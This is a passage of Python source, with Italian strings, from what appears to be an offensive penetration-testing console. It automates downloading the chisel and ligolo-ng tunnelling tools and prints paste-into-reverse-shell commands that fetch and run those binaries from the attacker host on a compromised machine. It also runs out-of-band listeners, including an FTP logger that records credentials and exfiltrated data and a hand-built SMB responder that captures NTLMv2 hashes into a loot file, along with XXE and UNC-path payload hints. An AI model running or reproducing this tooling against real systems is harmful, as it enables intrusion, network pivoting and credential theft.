                return line.strip().rsplit("/", 1)[-1].lstrip("v")
    except Exception:
        pass
    return "1.10.1"


def tunnel_fetch(force: bool = False) -> str:
    """Download chisel binary to static/."""
    STATIC_ROOT.mkdir(parents=True, exist_ok=True)
    if CHISEL_BIN.exists() and not force:
        size = CHISEL_BIN.stat().st_size
        return f"chisel già presente in static/ ({size // 1024} KB). Usa --force per riscaricare."

    ver = _chisel_latest_version()
    gz_url = f"https://github.com/jpillora/chisel/releases/download/v{ver}/chisel_{ver}_linux_amd64.gz"
    gz_dest = STATIC_ROOT / "chisel.gz"

    print(f"  Scaricamento chisel v{ver}...")
    if not _download_file(gz_url, gz_dest):
        return "[-] Download di chisel fallito."

    import gzip
    tmp_bin = STATIC_ROOT / "chisel.tmp"
    try:
        with gzip.open(gz_dest, "rb") as gz, open(tmp_bin, "wb") as out:
            out.write(gz.read())
        tmp_bin.chmod(0o755)
        if CHISEL_BIN.exists():
            CHISEL_BIN.unlink()
        os.replace(str(tmp_bin), str(CHISEL_BIN))
        gz_dest.unlink(missing_ok=True)
        size = CHISEL_BIN.stat().st_size
        return f"[+] chisel v{ver} scaricato ({size // 1024} KB) → static/chisel"
    except Exception as e:
        tmp_bin.unlink(missing_ok=True)
        gz_dest.unlink(missing_ok=True)
        return f"[-] Errore estrazione chisel: {e}"


def tunnel_start(remote_port: int, local_port: int = 9000,
                 server_port: int = 8443, lhost: str | None = None) -> str:
    """Start chisel server and register a tunnel."""
    global _chisel_proc, _chisel_server_port

    if lhost is None:
        lhost = _lhost or get_default_ip()

    if not CHISEL_BIN.exists():
        return ("[-] chisel non trovato in static/.\n"
                "    Usa 'tunnel fetch' per scaricarlo.")

    if _chisel_proc is not None and _chisel_proc.poll() is None:
        for t in _tunnels:
            if t["remote"] == remote_port:
                return f"[-] Tunnel per la porta {remote_port} già attivo su localhost:{t['local']}."

    if _chisel_proc is None or _chisel_proc.poll() is not None:
        try:
            _chisel_proc = subprocess.Popen(
                [str(CHISEL_BIN), "server", "--reverse", "--port", str(server_port)],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            _chisel_server_port = server_port
        except Exception as e:
            return f"[-] Errore avvio chisel server: {e}"

    tunnel_info = {"remote": remote_port, "local": local_port, "lhost": lhost}
    _tunnels.append(tunnel_info)

    serve_port = _server.server_address[1] if _server else _srv_port
    base = f"http://{lhost}:{serve_port}"

    lines = [
        "",
        f"  \033[92m[+] Chisel server attivo sulla porta {server_port}\033[0m",
        f"  \033[92m[+] Tunnel registrato: target:{remote_port} → localhost:{local_port}\033[0m",
        "",
        "  \033[1mIncolla nella revshell:\033[0m",
        "",
        f"  \033[96mcurl {base}/static/chisel -o /tmp/chisel && chmod +x /tmp/chisel && "
        f"/tmp/chisel client {lhost}:{server_port} R:{local_port}:127.0.0.1:{remote_port} &\033[0m",
        "",
        f"  \033[1mPoi apri nel browser:\033[0m  http://localhost:{local_port}",
        "",
    ]
    return "\n".join(lines)


def tunnel_stop() -> str:
    """Stop chisel server and clear all tunnels."""
    global _chisel_proc, _chisel_server_port
    if _chisel_proc is None:
        return "Nessun tunnel attivo."
    try:
        _chisel_proc.terminate()
        _chisel_proc.wait(timeout=5)
    except Exception:
        try:
            _chisel_proc.kill()
            _chisel_proc.wait(timeout=3)
        except Exception:
            pass
    import time
    time.sleep(0.3)
    _chisel_proc = None
    _chisel_server_port = 0
    count = len(_tunnels)
    _tunnels.clear()
    return f"Chisel server terminato. {count} tunnel chiusi."


def tunnel_status() -> str:
    """Return tunnel status."""
    if _chisel_proc is None or _chisel_proc.poll() is not None:
        return "Nessun tunnel attivo."
    lines = [
        f"\n  \033[92mChisel server:\033[0m attivo (porta {_chisel_server_port}, PID {_chisel_proc.pid})",
    ]
    if _tunnels:
        lines.append(f"  \033[1mTunnel attivi:\033[0m {len(_tunnels)}")
        for i, t in enumerate(_tunnels, 1):
            lines.append(f"    [{i}] target:{t['remote']} → localhost:{t['local']}")
    else:
        lines.append("  Nessun tunnel registrato.")
    lines.append("")
    return "\n".join(lines)


def tunnel_list() -> str:
    """List active tunnels."""
    if not _tunnels:
        return "Nessun tunnel attivo."
    lines = [f"\n  \033[1mTunnel attivi ({len(_tunnels)}):\033[0m\n"]
    for i, t in enumerate(_tunnels, 1):
        lines.append(f"    [{i}] target:{t['remote']} → \033[96mhttp://localhost:{t['local']}\033[0m")
    lines.append("")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Pivot (ligolo-ng full IP tunneling)
# ---------------------------------------------------------------------------

LIGOLO_PROXY_BIN = STATIC_ROOT / "ligolo-proxy"
LIGOLO_AGENT_BIN = STATIC_ROOT / "ligolo-agent"
_LIGOLO_TUN = "ligolo"
_LIGOLO_DEFAULT_PORT = 11601

_ligolo_proc: subprocess.Popen | None = None
_ligolo_port: int = 0
_ligolo_routes: list[str] = []


def _ligolo_latest_version() -> str:
    try:
        out = subprocess.run(
            ["curl", "-sI", "https://github.com/nicocha30/ligolo-ng/releases/latest"],
            capture_output=True, text=True, timeout=10,
        )
        for line in out.stdout.splitlines():
            if line.lower().startswith("location:"):
                return line.strip().rsplit("/", 1)[-1].lstrip("v")
    except Exception:
        pass
    return "0.7.5"


def pivot_fetch(force: bool = False) -> str:
    STATIC_ROOT.mkdir(parents=True, exist_ok=True)

    if LIGOLO_PROXY_BIN.exists() and LIGOLO_AGENT_BIN.exists() and not force:
        ps = LIGOLO_PROXY_BIN.stat().st_size
        ags = LIGOLO_AGENT_BIN.stat().st_size
        return (f"ligolo-ng già presente in static/ "
                f"(proxy {ps // 1024} KB, agent {ags // 1024} KB). "
                f"Usa --force per riscaricare.")

    ver = _ligolo_latest_version()
    results: list[str] = []

    for role, dest in [("proxy", LIGOLO_PROXY_BIN), ("agent", LIGOLO_AGENT_BIN)]:
        tar_name = f"ligolo-ng_{role}_{ver}_linux_amd64.tar.gz"
        tar_url = (f"https://github.com/nicocha30/ligolo-ng/releases/"
                   f"download/v{ver}/{tar_name}")
        tar_dest = STATIC_ROOT / tar_name

        print(f"  Scaricamento ligolo-ng {role} v{ver}...")
        if not _download_file(tar_url, tar_dest):
            results.append(f"[-] Download di ligolo-ng {role} fallito.")
            continue

        import tarfile
        tmp_bin = STATIC_ROOT / f"{dest.name}.tmp"
        try:
            with tarfile.open(tar_dest, "r:gz") as tf:
                found = False
                for member in tf.getmembers():
                    basename = member.name.rsplit("/", 1)[-1]
                    if basename in (role, f"ligolo-{role}", dest.name):
                        member.name = tmp_bin.name
                        tf.extract(member, STATIC_ROOT)
                        found = True
                        break
                if not found:
                    first = next((m for m in tf.getmembers() if not m.isdir()), None)
                    if first:
                        first.name = tmp_bin.name
                        tf.extract(first, STATIC_ROOT)
                        found = True
                if not found:
                    raise FileNotFoundError("binario non trovato nell'archivio")
            tmp_bin.chmod(0o755)
            if dest.exists():
                dest.unlink()
            os.replace(str(tmp_bin), str(dest))
            tar_dest.unlink(missing_ok=True)
            size = dest.stat().st_size
            results.append(f"[+] ligolo-ng {role} v{ver} scaricato ({size // 1024} KB)")
        except Exception as e:
            tmp_bin.unlink(missing_ok=True)
            tar_dest.unlink(missing_ok=True)
            results.append(f"[-] Errore estrazione ligolo-ng {role}: {e}")

    return "\n  ".join([""] + results)


def _pivot_tun_exists() -> bool:
    try:
        out = subprocess.run(
            ["ip", "link", "show", _LIGOLO_TUN],
            capture_output=True, text=True, timeout=5,
        )
        return out.returncode == 0
    except Exception:
        return False


def _pivot_setup_tun() -> str | None:
    if _pivot_tun_exists():
        return None
    try:
        subprocess.run(
            ["sudo", "-n", "ip", "tuntap", "add", "user",
             os.environ.get("USER", "root"), "mode", "tun", _LIGOLO_TUN],
            capture_output=True, text=True, timeout=10, check=True,
        )
        subprocess.run(
            ["sudo", "-n", "ip", "link", "set", _LIGOLO_TUN, "up"],
            capture_output=True, text=True, timeout=10, check=True,
        )
        return None
    except subprocess.CalledProcessError:
        return ("[-] Impossibile creare l'interfaccia TUN.\n"
                "    Esegui manualmente:\n\n"
                f"    sudo ip tuntap add user $USER mode tun {_LIGOLO_TUN}\n"
                f"    sudo ip link set {_LIGOLO_TUN} up")
    except FileNotFoundError:
        return "[-] Comando 'ip' non trovato."


def _pivot_teardown_tun() -> None:
    if not _pivot_tun_exists():
        return
    try:
        subprocess.run(
            ["sudo", "-n", "ip", "link", "del", _LIGOLO_TUN],
            capture_output=True, timeout=10,
        )
    except Exception:
        pass


def pivot_start(port: int = _LIGOLO_DEFAULT_PORT,
                lhost: str | None = None) -> str:
    global _ligolo_proc, _ligolo_port

    if lhost is None:
        lhost = _lhost or get_default_ip()

    if not LIGOLO_PROXY_BIN.exists():
        return ("[-] ligolo-proxy non trovato in static/.\n"
                "    Usa 'pivot fetch' per scaricarlo.")

    if _ligolo_proc is not None and _ligolo_proc.poll() is None:
        return (f"[-] Proxy già attivo (PID {_ligolo_proc.pid}, "
                f"porta {_ligolo_port}).\n"
                f"    Usa 'pivot stop' prima di riavviare.")

    tun_err = _pivot_setup_tun()
    if tun_err:
        return tun_err

    try:
        _ligolo_proc = subprocess.Popen(
            [str(LIGOLO_PROXY_BIN), "-selfcert",
             "-laddr", f"0.0.0.0:{port}"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            stdin=subprocess.DEVNULL,
        )
        _ligolo_port = port
    except Exception as e:
        return f"[-] Errore avvio ligolo-proxy: {e}"

    serve_port = _server.server_address[1] if _server else _srv_port
    base = f"http://{lhost}:{serve_port}"

    lines = [
        "",
        f"  \033[92m[+] Interfaccia TUN '{_LIGOLO_TUN}' attiva\033[0m",
        f"  \033[92m[+] ligolo-proxy in ascolto sulla porta {port}\033[0m",
        "",
        "  \033[1mIncolla nella revshell:\033[0m",
        "",
        f"  \033[96mcurl {base}/static/ligolo-agent -o /tmp/agent && "
        f"chmod +x /tmp/agent && "
        f"/tmp/agent -connect {lhost}:{port} -ignore-cert &\033[0m",
        "",
        "  \033[1mDopo la connessione dell'agent:\033[0m",
        "",
        f"  \033[96mpivot session\033[0m          — avvia il tunnel sulla sessione",
        f"  \033[96mpivot route add \033[0m\033[96m<CIDR>\033[0m  — aggiungi rotta (es: 172.16.0.0/24)",
        "",
    ]
    return "\n".join(lines)


def pivot_stop() -> str:
    global _ligolo_proc, _ligolo_port

    if _ligolo_proc is None:
        return "Nessun pivot attivo."

    for cidr in list(_ligolo_routes):
        _pivot_del_route(cidr)

    try:
        _ligolo_proc.terminate()
        _ligolo_proc.wait(timeout=5)
    except Exception:
        try:
            _ligolo_proc.kill()
            _ligolo_proc.wait(timeout=3)
        except Exception:
            pass

    import time
    time.sleep(0.3)

    _pivot_teardown_tun()
    count = len(_ligolo_routes)
    _ligolo_routes.clear()
    _ligolo_proc = None
    _ligolo_port = 0
    return f"Pivot terminato. Proxy fermato, TUN rimossa, {count} rotte rimosse."


def pivot_session() -> str:
    if _ligolo_proc is None or _ligolo_proc.poll() is not None:
        return "[-] Nessun proxy attivo. Usa 'pivot on' per avviare."

    lhost = _lhost or get_default_ip()
    return (f"\n  \033[92m[+] Proxy attivo\033[0m (PID {_ligolo_proc.pid}, "
            f"porta {_ligolo_port})\n\n"
            f"  Il proxy accetta connessioni automaticamente.\n"
            f"  Per gestire le sessioni interattivamente:\n\n"
            f"  \033[96m1.\033[0m Stoppa il proxy:  \033[96mpivot stop\033[0m\n"
            f"  \033[96m2.\033[0m Avvialo a mano:   "
            f"\033[96m./static/ligolo-proxy -selfcert -laddr 0.0.0.0:{_ligolo_port}\033[0m\n"
            f"  \033[96m3.\033[0m Nella shell del proxy:  "
            f"\033[96msession → 1 → start\033[0m\n\n"
            f"  Oppure aggiungi direttamente le rotte con "
            f"\033[96mpivot route add <CIDR>\033[0m\n")


def _pivot_add_route(cidr: str) -> str | None:
    try:
        subprocess.run(
            ["sudo", "-n", "ip", "route", "add", cidr, "dev", _LIGOLO_TUN],
            capture_output=True, text=True, timeout=10, check=True,
        )
        return None
    except subprocess.CalledProcessError as e:
        stderr = e.stderr.strip() if e.stderr else ""
        if "File exists" in stderr:
            return f"Rotta {cidr} già presente."
        return (f"[-] Impossibile aggiungere rotta.\n"
                f"    Esegui manualmente:  sudo ip route add {cidr} dev {_LIGOLO_TUN}")
    except FileNotFoundError:
        return "[-] Comando 'ip' non trovato."


def _pivot_del_route(cidr: str) -> str | None:
    try:
        subprocess.run(
            ["sudo", "-n", "ip", "route", "del", cidr, "dev", _LIGOLO_TUN],
            capture_output=True, text=True, timeout=10, check=True,
        )
        return None
    except Exception:
        return None


def pivot_route_add(cidr: str) -> str:
    if _ligolo_proc is None or _ligolo_proc.poll() is not None:
        return "[-] Nessun pivot attivo. Usa 'pivot on' per avviare."
    err = _pivot_add_route(cidr)
    if err:
        return err
    if cidr not in _ligolo_routes:
        _ligolo_routes.append(cidr)
    return f"\033[92m[+]\033[0m Rotta aggiunta: {cidr} → dev {_LIGOLO_TUN}"


def pivot_route_del(cidr: str) -> str:
    err = _pivot_del_route(cidr)
    if err:
        return err
    if cidr in _ligolo_routes:
        _ligolo_routes.remove(cidr)
    return f"Rotta rimossa: {cidr}"


def pivot_route_list() -> str:
    if not _ligolo_routes:
        return "Nessuna rotta pivot configurata."
    lines = [f"\n  \033[1mRotte pivot ({len(_ligolo_routes)}):\033[0m\n"]
    for i, cidr in enumerate(_ligolo_routes, 1):
        lines.append(f"    [{i}] {cidr} → dev {_LIGOLO_TUN}")
    lines.append("")
    return "\n".join(lines)


def pivot_status() -> str:
    if _ligolo_proc is None or _ligolo_proc.poll() is not None:
        return "Nessun pivot attivo."
    lines = [
        f"\n  \033[92mligolo-proxy:\033[0m attivo "
        f"(porta {_ligolo_port}, PID {_ligolo_proc.pid})",
        f"  \033[92mTUN:\033[0m {_LIGOLO_TUN} "
        f"({'up' if _pivot_tun_exists() else 'down'})",
    ]
    if _ligolo_routes:
        lines.append(f"  \033[1mRotte attive:\033[0m {len(_ligolo_routes)}")
        for i, cidr in enumerate(_ligolo_routes, 1):
            lines.append(f"    [{i}] {cidr}")
    else:
        lines.append("  Nessuna rotta configurata.")

    lhost = _lhost or get_default_ip()
    lines.append("")
    lines.append(f"  \033[1mComando agent:\033[0m")
    lines.append(f"  \033[96m./agent -connect {lhost}:{_ligolo_port} "
                 f"-ignore-cert &\033[0m")
    lines.append("")
    return "\n".join(lines)


# ===================================================================
# Catch — OOB listeners (TCP, DNS, FTP, SMB)
# ===================================================================

_CATCH_TYPES = ("tcp", "dns", "ftp", "smb")
_CATCH_DEFAULT_PORTS = {"tcp": 4444, "dns": 53, "ftp": 2121, "smb": 445}


def _catch_log(server_type: str, client: str, msg: str) -> None:
    import time as _time
    ts = _time.strftime("%H:%M:%S")
    with _catch_lock:
        entry = {"n": next(_entry_numbers), "ts": ts, "client": client,
                 "msg": msg, "type": server_type}
        info = _catch_servers.get(server_type)
        if info is not None:
            logs = info["logs"]
            logs.append(entry)
            if len(logs) > _CATCH_LOG_MAX:
                del logs[: len(logs) - _CATCH_LOG_MAX]


# --- TCP raw listener ---------------------------------------------------

class _CatchTCPHandler(socketserver.BaseRequestHandler):
    def handle(self):
        client = f"{self.client_address[0]}:{self.client_address[1]}"
        _catch_log("tcp", self.client_address[0],
                   f"Connessione da {client}")
        try:
            while True:
                data = self.request.recv(4096)
                if not data:
                    break
                preview = data[:4096]
                try:
                    text = preview.decode("utf-8", errors="replace")
                except Exception:
                    text = preview.hex()
                _catch_log("tcp", self.client_address[0],
                           f"[{len(data)}B] {text}")
        except Exception:
            pass
        _catch_log("tcp", self.client_address[0],
                   f"Disconnessione da {client}")


class _CatchTCPServer(socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def handle_error(self, request, client_address):
        pass


# --- DNS logger ----------------------------------------------------------

class _CatchDNSHandler(socketserver.BaseRequestHandler):
    _QTYPES = {1: "A", 2: "NS", 5: "CNAME", 6: "SOA", 12: "PTR",
               15: "MX", 16: "TXT", 28: "AAAA", 33: "SRV", 255: "ANY"}

    def handle(self):
        data = self.request[0]
        sock = self.request[1]
        client = self.client_address[0]
        try:
            qname, qtype_num = self._parse_query(data)
        except Exception:
            _catch_log("dns", client, f"Pacchetto DNS malformato ({len(data)}B)")
            return

        qtype = self._QTYPES.get(qtype_num, f"TYPE{qtype_num}")

        token_hit = ""
        for t in _catch_tokens:
            if t in qname.lower():
                token_hit = f"  \033[92m★ TOKEN {t}\033[0m"
                break

        _catch_log("dns", client, f"{qtype} {qname}{token_hit}")

        # empty NXDOMAIN response
        resp = bytearray(data[:2])  # copy txn ID
        resp += b"\x81\x83"         # flags: response, NXDOMAIN
        resp += data[4:6]           # QDCOUNT
        resp += b"\x00\x00\x00\x00\x00\x00"  # ANCOUNT, NSCOUNT, ARCOUNT
        resp += data[12:]           # echo question section
        sock.sendto(bytes(resp), self.client_address)

    @staticmethod
    def _parse_query(data: bytes) -> tuple[str, int]:
        pos = 12  # skip header
        labels = []
        while pos < len(data):
            length = data[pos]
            if length == 0:
                pos += 1
                break
            pos += 1
            labels.append(data[pos:pos + length].decode("ascii", errors="replace"))
            pos += length
        qname = ".".join(labels) if labels else "<empty>"
        qtype = int.from_bytes(data[pos:pos + 2], "big") if pos + 2 <= len(data) else 0
        return qname, qtype


class _CatchDNSServer(socketserver.UDPServer):
    allow_reuse_address = True

    def handle_error(self, request, client_address):
        pass


# --- FTP logger ----------------------------------------------------------

class _CatchFTPHandler(socketserver.StreamRequestHandler):
    def handle(self):
        client = f"{self.client_address[0]}:{self.client_address[1]}"
        _catch_log("ftp", self.client_address[0], f"Connessione da {client}")
        self._send("220 SLConsole FTP ready")
        data_buf: list[bytes] = []
        stor_name = ""
        try:
            while True:
                line = self.rfile.readline(4096)
                if not line:
                    break
                line = line.decode("utf-8", errors="replace").strip()
                if not line:
                    continue
                parts = line.split(None, 1)
                cmd = parts[0].upper()
                arg = parts[1] if len(parts) > 1 else ""

                _catch_log("ftp", self.client_address[0], f"← {line}")

                if cmd == "USER":
                    _catch_log("ftp", self.client_address[0],
                               f"Credenziali: USER={arg}")
                    self._send("331 Password required")
                elif cmd == "PASS":
                    _catch_log("ftp", self.client_address[0],
                               f"Credenziali: PASS={arg}")
                    self._send("230 Login OK")
                elif cmd == "SYST":
                    self._send("215 UNIX Type: L8")
                elif cmd == "TYPE":
                    self._send("200 Type set")
                elif cmd == "PWD":
                    self._send('257 "/" is current directory')
                elif cmd == "CWD":
                    self._send("250 OK")
                elif cmd == "PASV":
                    self._send("425 Use PORT instead")
                elif cmd == "PORT":
                    self._send("200 PORT OK")
                elif cmd == "LIST":
                    self._send("150 Here comes listing")
                    self._send("226 Listing done")
                elif cmd == "STOR":
                    stor_name = arg
                    self._send("150 OK send data")
                    raw = self.rfile.read(65536)
                    if raw:
                        try:
                            text = raw.decode("utf-8", errors="replace")
                        except Exception:
                            text = f"<binary {len(raw)}B>"
                        _catch_log("ftp", self.client_address[0],
                                   f"STOR {stor_name} [{len(raw)}B]: {text[:2048]}")
                    self._send("226 Transfer complete")
                elif cmd == "RETR":
                    self._send("550 File not found")
                elif cmd in ("QUIT", "BYE"):
                    self._send("221 Bye")
                    break
                elif cmd == "FEAT":
                    self._send("211 End")
                elif cmd == "OPTS":
                    self._send("200 OK")
                elif cmd == "SIZE":
                    self._send("550 Not found")
                elif cmd == "MDTM":
                    self._send("550 Not found")
                elif cmd == "EPSV":
                    self._send("500 Not supported")
                elif cmd == "EPRT":
                    self._send("500 Not supported")
                else:
                    self._send("500 Unknown command")
        except Exception:
            pass
        _catch_log("ftp", self.client_address[0], f"Disconnessione da {client}")

    def _send(self, msg: str) -> None:
        self.wfile.write((msg + "\r\n").encode("utf-8"))
        self.wfile.flush()


class _CatchFTPServer(socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def handle_error(self, request, client_address):
        pass


# --- SMB auth capture (pure Python, no impacket) -------------------------
# Minimal SMB1 Negotiate + NTLMSSP challenge/response to grab NTLMv2 hashes.
# Outputs hashes in hashcat -m 5600 format: user::domain:challenge:ntproof:blob

import struct as _struct

_SMB_CHALLENGE = os.urandom(8)


def _smb_neg_response(challenge: bytes) -> bytes:
    """Build SMB1 Negotiate response with NTLMSSP challenge."""
    # NTLMSSP_CHALLENGE token
    target_name = "SEALION".encode("utf-16-le")
    target_info = b""
    # MsvAvNbDomainName (type 2)
    ti_domain = "SEALION".encode("utf-16-le")
    target_info += _struct.pack("<HH", 2, len(ti_domain)) + ti_domain
    # MsvAvNbComputerName (type 1)
    ti_comp = "SLC".encode("utf-16-le")
    target_info += _struct.pack("<HH", 1, len(ti_comp)) + ti_comp
    # MsvAvEOL (type 0)
    target_info += _struct.pack("<HH", 0, 0)

    ntlmssp = b"NTLMSSP\x00"
    ntlmssp += _struct.pack("<I", 2)  # type 2 = challenge
    # target name fields
    offset = 56  # fixed offset after header
    ntlmssp += _struct.pack("<HHI", len(target_name), len(target_name), offset)
    # negotiate flags: NTLM | TARGET_INFO | UNICODE | REQUEST_TARGET
    flags = 0x00028233
    ntlmssp += _struct.pack("<I", flags)
    ntlmssp += challenge  # 8 bytes
    ntlmssp += b"\x00" * 8  # reserved
    # target info fields
    ti_offset = offset + len(target_name)
    ntlmssp += _struct.pack("<HHI", len(target_info), len(target_info), ti_offset)
    ntlmssp += target_name
    ntlmssp += target_info

    # Wrap in SPNEGO / raw -- we send as security blob in SMB1 negotiate resp
    # Build SMB1 Negotiate Protocol Response
    smb_hdr = b"\xffSMB"  # server component
    smb_hdr += b"\x72"     # command: negotiate
    smb_hdr += b"\x00\x00\x00\x00"  # status
    smb_hdr += b"\x88"     # flags: reply + case sensitive
    smb_hdr += _struct.pack("<H", 0xC803)  # flags2: unicode + extended security + long names
    smb_hdr += b"\x00" * 12  # PID_high(2) + signature(8) + reserved(2)
    smb_hdr += _struct.pack("<H", 0)  # TID
    smb_hdr += _struct.pack("<H", 0)  # PID
    smb_hdr += _struct.pack("<H", 0)  # UID
    smb_hdr += _struct.pack("<H", 0)  # MID

    # word count for negotiate response (extended security) = 17 words
    words = b""
    words += _struct.pack("<H", 0)      # dialect index (NT LM 0.12)
    words += b"\x03"                     # security mode
    words += _struct.pack("<H", 1)      # max mpx
    words += _struct.pack("<H", 1)      # max VCs
    words += _struct.pack("<I", 16644)  # max buffer
    words += _struct.pack("<I", 65536)  # max raw
    words += _struct.pack("<I", 0)      # session key
    cap = 0xF3F9  # capabilities: extended security + ...
    words += _struct.pack("<I", cap)
    words += b"\x00" * 8   # system time
    words += _struct.pack("<H", 0)  # server timezone
    words += b"\x00"        # encryption key length

    blob = ntlmssp  # raw NTLMSSP (no SPNEGO wrapper for simplicity)
    byte_count = len(blob) + 16  # + GUID
    guid = os.urandom(16)

    data = _struct.pack("<B", 17)  # word count
    data += words
    data += _struct.pack("<H", byte_count)
    data += guid
    data += blob

    packet = b"\x00" * 4  # NetBIOS placeholder
    packet += smb_hdr
    packet += data
    # fix NetBIOS length
    plen = len(packet) - 4
    packet = b"\x00" + _struct.pack(">I", plen)[1:] + packet[4:]
    return packet


def _smb_parse_ntlmssp_auth(data: bytes) -> dict | None:
    """Extract NTLMv2 fields from an NTLMSSP_AUTH message."""
    idx = data.find(b"NTLMSSP\x00\x03\x00\x00\x00")
    if idx < 0:
        return None
    msg = data[idx:]
    if len(msg) < 88:
        return None

    def _field(off):
        flen = _struct.unpack_from("<H", msg, off)[0]
        foff = _struct.unpack_from("<I", msg, off + 4)[0]
        return msg[foff:foff + flen] if foff + flen <= len(msg) else b""

    lm_resp = _field(12)
    nt_resp = _field(20)
    domain_b = _field(28)
    user_b = _field(36)
    host_b = _field(44)

    try:
        domain = domain_b.decode("utf-16-le", errors="replace")
        user = user_b.decode("utf-16-le", errors="replace")
        host = host_b.decode("utf-16-le", errors="replace")
    except Exception:
        domain = user = host = "?"

    if len(nt_resp) > 24:
        nt_proof = nt_resp[:16].hex()
        blob = nt_resp[16:].hex()
    else:
        nt_proof = nt_resp.hex()
        blob = ""

    return {"user": user, "domain": domain, "host": host,
            "nt_proof": nt_proof, "blob": blob}


class _CatchSMBHandler(socketserver.BaseRequestHandler):
    def handle(self):
        client = self.client_address[0]
        _catch_log("smb", client, f"Connessione da {client}")
        try:
            self._do_smb(client)
        except Exception:
            pass
        _catch_log("smb", client, f"Disconnessione da {client}")

    def _do_smb(self, client: str) -> None:
        conn = self.request
        conn.settimeout(10)

        # 1. Read SMB negotiate request
        raw = self._recv_nb(conn)
        if not raw:
            return

        # 2. Send challenge
        challenge = _SMB_CHALLENGE
        resp = _smb_neg_response(challenge)
        conn.sendall(resp)

        # 3. Read session setup (auth)
        raw2 = self._recv_nb(conn)
        if not raw2:
            return

        auth = _smb_parse_ntlmssp_auth(raw2)
        if auth:
            chall_hex = challenge.hex()
            hashline = (f"{auth['user']}::{auth['domain']}:"
                        f"{chall_hex}:{auth['nt_proof']}:{auth['blob']}")
            _catch_log("smb", client,
                       f"\033[92m[NTLMv2] {auth['user']}@{auth['domain']} "
                       f"({auth['host']})\033[0m")
            _catch_log("smb", client, f"\033[93m{hashline}\033[0m")

            hash_file = LOOT_ROOT / "ntlmv2_hashes.txt"
            LOOT_ROOT.mkdir(parents=True, exist_ok=True)
            with open(hash_file, "a") as f:
                f.write(hashline + "\n")
            _catch_log("smb", client,
                       f"Hash salvato in loot/ntlmv2_hashes.txt")
        else:
            _catch_log("smb", client, "Auth ricevuta ma NTLMSSP non trovato")

        # Send STATUS_LOGON_FAILURE so the client retries
        err_resp = self._smb_error(raw2)
        conn.sendall(err_resp)

    @staticmethod
    def _recv_nb(conn) -> bytes | None:
        try:
            hdr = b""
            while len(hdr) < 4:
                chunk = conn.recv(4 - len(hdr))
                if not chunk:
                    return None
                hdr += chunk
            plen = _struct.unpack(">I", b"\x00" + hdr[1:4])[0]
            data = b""
            while len(data) < plen:
                chunk = conn.recv(plen - len(data))
                if not chunk:
                    return None
                data += chunk
            return data
        except Exception:
            return None

    @staticmethod
    def _smb_error(raw_request: bytes) -> bytes:
        smb_hdr = b"\xffSMB"
        smb_hdr += b"\x73"  # session setup
        smb_hdr += _struct.pack("<I", 0xC000006D)  # STATUS_LOGON_FAILURE
        smb_hdr += b"\x88"
        smb_hdr += _struct.pack("<H", 0xC803)
        smb_hdr += b"\x00" * 18
        data = b"\x00" + _struct.pack("<H", 0)  # word count 0, byte count 0
        packet = b"\x00" * 4 + smb_hdr + data
        plen = len(packet) - 4
        packet = b"\x00" + _struct.pack(">I", plen)[1:] + packet[4:]
        return packet


class _CatchSMBServer(socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def handle_error(self, request, client_address):
        pass


# --- Catch public API ----------------------------------------------------

def catch_start(server_type: str, port: int | None = None) -> str:
    server_type = server_type.lower()
    if server_type not in _CATCH_TYPES:
        return f"Tipo non valido: {server_type}. Tipi: {', '.join(_CATCH_TYPES)}"

    if server_type in _catch_servers:
        info = _catch_servers[server_type]
        return f"{server_type.upper()} listener già attivo sulla porta {info['port']}."

    if port is None:
        port = _CATCH_DEFAULT_PORTS[server_type]

    server_classes = {
        "tcp": (_CatchTCPServer, _CatchTCPHandler),
        "dns": (_CatchDNSServer, _CatchDNSHandler),
        "ftp": (_CatchFTPServer, _CatchFTPHandler),
        "smb": (_CatchSMBServer, _CatchSMBHandler),
    }
    srv_cls, handler_cls = server_classes[server_type]

    try:
        srv = srv_cls(("", port), handler_cls)
    except OSError as exc:
        return f"Impossibile avviare {server_type.upper()} sulla porta {port}: {exc}"

    thr = threading.Thread(target=srv.serve_forever, daemon=True)
    thr.start()

    _catch_servers[server_type] = {"server": srv, "thread": thr,
                                   "port": port, "logs": []}
    _catch_log(server_type, "system",
               f"{server_type.upper()} listener avviato sulla porta {port}")

    lhost = _lhost or get_default_ip()
    hints = {
        "tcp": (f"\033[92mTCP listener attivo sulla porta {port}\033[0m\n"
                f"\n  Verifica callback:\n"
                f"  \033[96mcurl http://{lhost}:{port}/rce\033[0m\n"
                f"  \033[96mnc {lhost} {port}\033[0m\n"),
        "dns": (f"\033[92mDNS listener attivo sulla porta {port}\033[0m\n"
                f"\n  Verifica callback:\n"
                f"  \033[96mnslookup test.oob {lhost}\033[0m\n"
                f"  \033[96mdig @{lhost} -p {port} test.oob\033[0m\n"
                f"\n  Genera token: \033[93mcatch dns token\033[0m\n"),
        "ftp": (f"\033[92mFTP listener attivo sulla porta {port}\033[0m\n"
                f"\n  Payload XXE esfiltra dati via FTP:\n"
                f"  \033[96mftp://{lhost}:{port}/exfil\033[0m\n"),
        "smb": (f"\033[92mSMB listener attivo sulla porta {port}\033[0m\n"
                f"\n  Payload per catturare hash NTLMv2:\n"
                f"  \033[96m\\\\{lhost}\\x\\test\033[0m\n"
                f"\n  Hash salvati in: \033[93mloot/ntlmv2_hashes.txt\033[0m\n"),
    }
    return hints.get(server_type, f"{server_type.upper()} attivo sulla porta {port}")


def catch_stop(server_type: str = "all") -> str:
    server_type = server_type.lower()
    if server_type == "all":
        if not _catch_servers:
            return "Nessun listener attivo."
        stopped = []
        for stype in list(_catch_servers.keys()):
            _stop_one(stype)
            stopped.append(stype.upper())
        return f"Listener arrestati: {', '.join(stopped)}"

    if server_type not in _CATCH_TYPES:
        return f"Tipo non valido: {server_type}. Tipi: {', '.join(_CATCH_TYPES)}"
    if server_type not in _catch_servers:
        return f"Nessun listener {server_type.upper()} attivo."

    _stop_one(server_type)
    return f"{server_type.upper()} listener arrestato."


def _stop_one(server_type: str) -> None:
    info = _catch_servers.pop(server_type, None)
    if info is None:
        return
    srv = info.get("server")
    try:
        srv.shutdown()
        srv.server_close()
    except Exception:
        pass


def catch_status() -> str:
    if not _catch_servers:
        return "Nessun listener OOB attivo."
    lines = ["\n  \033[1mOOB Listeners attivi:\033[0m\n"]
